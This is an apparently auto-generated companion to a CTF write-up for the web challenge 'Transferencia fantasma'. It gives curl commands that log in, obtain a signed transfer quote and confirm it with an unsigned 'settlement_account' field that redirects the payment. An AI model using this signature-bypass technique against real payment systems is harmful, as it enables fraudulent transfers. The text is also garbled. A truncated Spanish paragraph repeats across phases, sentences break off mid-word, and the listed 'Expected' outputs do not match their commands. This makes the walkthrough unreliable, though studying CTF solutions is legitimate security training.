# Transferencia fantasma

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4BED84E88C201DDF`
> Repository: brunoanc/ahau-ctf-2026-writeups
> Original path: web/transferencia_fantasma/transferencia_fantasma.md
> Source: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/web/transferencia_fantasma/transferencia_fantasma.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Banco AHAU acaba de implementar cotizaciones firmadas para proteger sus transferencias. Sin embargo, algunos registros históricos sugieren que sus sistemas antiguos y nuevos no siempre interpretan las operaciones de la misma manera. Analiza la API, identifica la inconsistencia y recupera la flag. Credenciales: demo.player / transfer-2026 Comienza en POST /api/auth/login

## Concept

Banco AHAU acaba de implementar cotizaciones firmadas para proteger sus transferencias. Sin embargo, algunos registros históricos sugieren que sus sistemas antiguos y nuevos no siempre interpretan las operaciones de la misma manera. Analiza la API, identifica la inconsistencia y recupera la flag. Credenciales: demo.player / transfer-2026 Comienza en POST /api/auth/login

## Objective

Reproduce the documented solution for Transferencia fantasma and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Análisis
- Análisis (command 2)
- Análisis (command 3)
- Extracción

## Tools

curl

## Phases

### analysis: Análisis

Comencé haciendo login en el endpoint indicado: Inicialmente, el servidor devolvía únicamente: Como el enunciado hablaba de cotizaciones firmadas, probé las rutas /api/transfers/quote y /api/transfers/confirm. Al enviar OPTIONS, ambas respondían 405 Method Not Allowed con Allow: POST. Además, un POST vacío producía errores 422 que mostraban los campos esperados. /api/transfers/quote requería: Mientras que /api/transfers/confirm esperaba un objeto quote y su signature. Lamentablemente, cualquier

```bash
curl -sS -X POST \
  'http://{target_ip}:18085/api/auth/login' \
  -H 'Content-Type: application/json' \
  --data-binary '{"username":"demo.player","password":"transfer-2026"}'
```

**Expected:** {"detail":"Source account is not owned by this identity"}

### analysis: Análisis (command 2)

Comencé haciendo login en el endpoint indicado: Inicialmente, el servidor devolvía únicamente: Como el enunciado hablaba de cotizaciones firmadas, probé las rutas /api/transfers/quote y /api/transfers/confirm. Al enviar OPTIONS, ambas respondían 405 Method Not Allowed con Allow: POST. Además, un POST vacío producía errores 422 que mostraban los campos esperados. /api/transfers/quote requería: Mientras que /api/transfers/confirm esperaba un objeto quote y su signature. Lamentablemente, cualquier

Documented artifact:
{
  "access_token":"ahau_demo_7e8d32b1",
  "token_type":"bearer"
}

**Expected:** {"detail":"Source account is not owned by this identity"}

### analysis: Análisis (command 3)

Comencé haciendo login en el endpoint indicado: Inicialmente, el servidor devolvía únicamente: Como el enunciado hablaba de cotizaciones firmadas, probé las rutas /api/transfers/quote y /api/transfers/confirm. Al enviar OPTIONS, ambas respondían 405 Method Not Allowed con Allow: POST. Además, un POST vacío producía errores 422 que mostraban los campos esperados. /api/transfers/quote requería: Mientras que /api/transfers/confirm esperaba un objeto quote y su signature. Lamentablemente, cualquier

Documented artifact:
{
  "source_account":"...",
  "destination_account":"...",
  "amount_minor":100
}

**Expected:** {"detail":"Source account is not owned by this identity"}

### analysis: Extracción

Primero solicité una cotización legítima hacia ese merchant: El servidor devolvió un quote firmado: Antes de utilizarlo, envié una cotización falsa agregando settlement_account como campo adicional en el nivel superior. La respuesta fue Invalid quote signature en vez del error común extra_forbidden, por lo que confirmé que el campo era reconocido por el servicio. Ahora envié el quote real, pero añadí el valor encontrado en la nota de procesamiento: La confirmación fue aceptada: Finalmente consul

```bash
curl -sS -X POST \
  'http://{target_ip}:18085/api/transfers/quote' \
  -H 'Authorization: Bearer ahau_demo_7e8d32b1' \
  -H 'Content-Type: application/json' \
  --data-binary '{
    "source_account":"acct-demo-7d30",
    "destination_account":"acct-merchant-2048",
    "amount_minor":100
  }'
```

### analysis: Extracción (command 2)

Primero solicité una cotización legítima hacia ese merchant: El servidor devolvió un quote firmado: Antes de utilizarlo, envié una cotización falsa agregando settlement_account como campo adicional en el nivel superior. La respuesta fue Invalid quote signature en vez del error común extra_forbidden, por lo que confirmé que el campo era reconocido por el servicio. Ahora envié el quote real, pero añadí el valor encontrado en la nota de procesamiento: La confirmación fue aceptada: Finalmente consul

Documented artifact:
{
  "quote":{
    "quote_id":"q_59uPc_9C-SectWIc",
    "source_account":"acct-demo-7d30",
    "destination_account":"acct-merchant-2048",
    "amount_minor":100,
    "expires_at":1788106889,
    "nonce":"uVLAPFknum_snjw1VOOqMQ"
  },
  "signature":"dbfb363aafddbd1370bbde074c23ace20bc75d1db779d1ae5bd91bf31196fcd7"
}

### analysis: Extracción (command 3)

Primero solicité una cotización legítima hacia ese merchant: El servidor devolvió un quote firmado: Antes de utilizarlo, envié una cotización falsa agregando settlement_account como campo adicional en el nivel superior. La respuesta fue Invalid quote signature en vez del error común extra_forbidden, por lo que confirmé que el campo era reconocido por el servicio. Ahora envié el quote real, pero añadí el valor encontrado en la nota de procesamiento: La confirmación fue aceptada: Finalmente consul

```bash
curl -sS -X POST \
  'http://{target_ip}:18085/api/transfers/confirm' \
  -H 'Authorization: Bearer ahau_demo_7e8d32b1' \
  -H 'Content-Type: application/json' \
  --data-binary '{
    "quote":{
      "quote_id":"q_59uPc_9C-SectWIc",
      "source_account":"acct-demo-7d30",
      "destination_account":"acct-merchant-2048",
      "amount_minor":100,
      "expires_at":1788106889,
      "nonce":"uVLAPFknum_snjw1VOOqMQ"
    },
    "signature":"dbfb363aafddbd1370bbde074c23ace20bc75d1db779d1ae5bd91bf31196fcd7",
    "settlement_account":"ops-settlement-archive"
  }'
```

## Source

- Repository: `brunoanc/ahau-ctf-2026-writeups`
- Path: `web/transferencia_fantasma/transferencia_fantasma.md`
- Commit: `3353491bacd5d51ee07ece74b7aea4c624d7bca8`
- URL: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/web/transferencia_fantasma/transferencia_fantasma.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
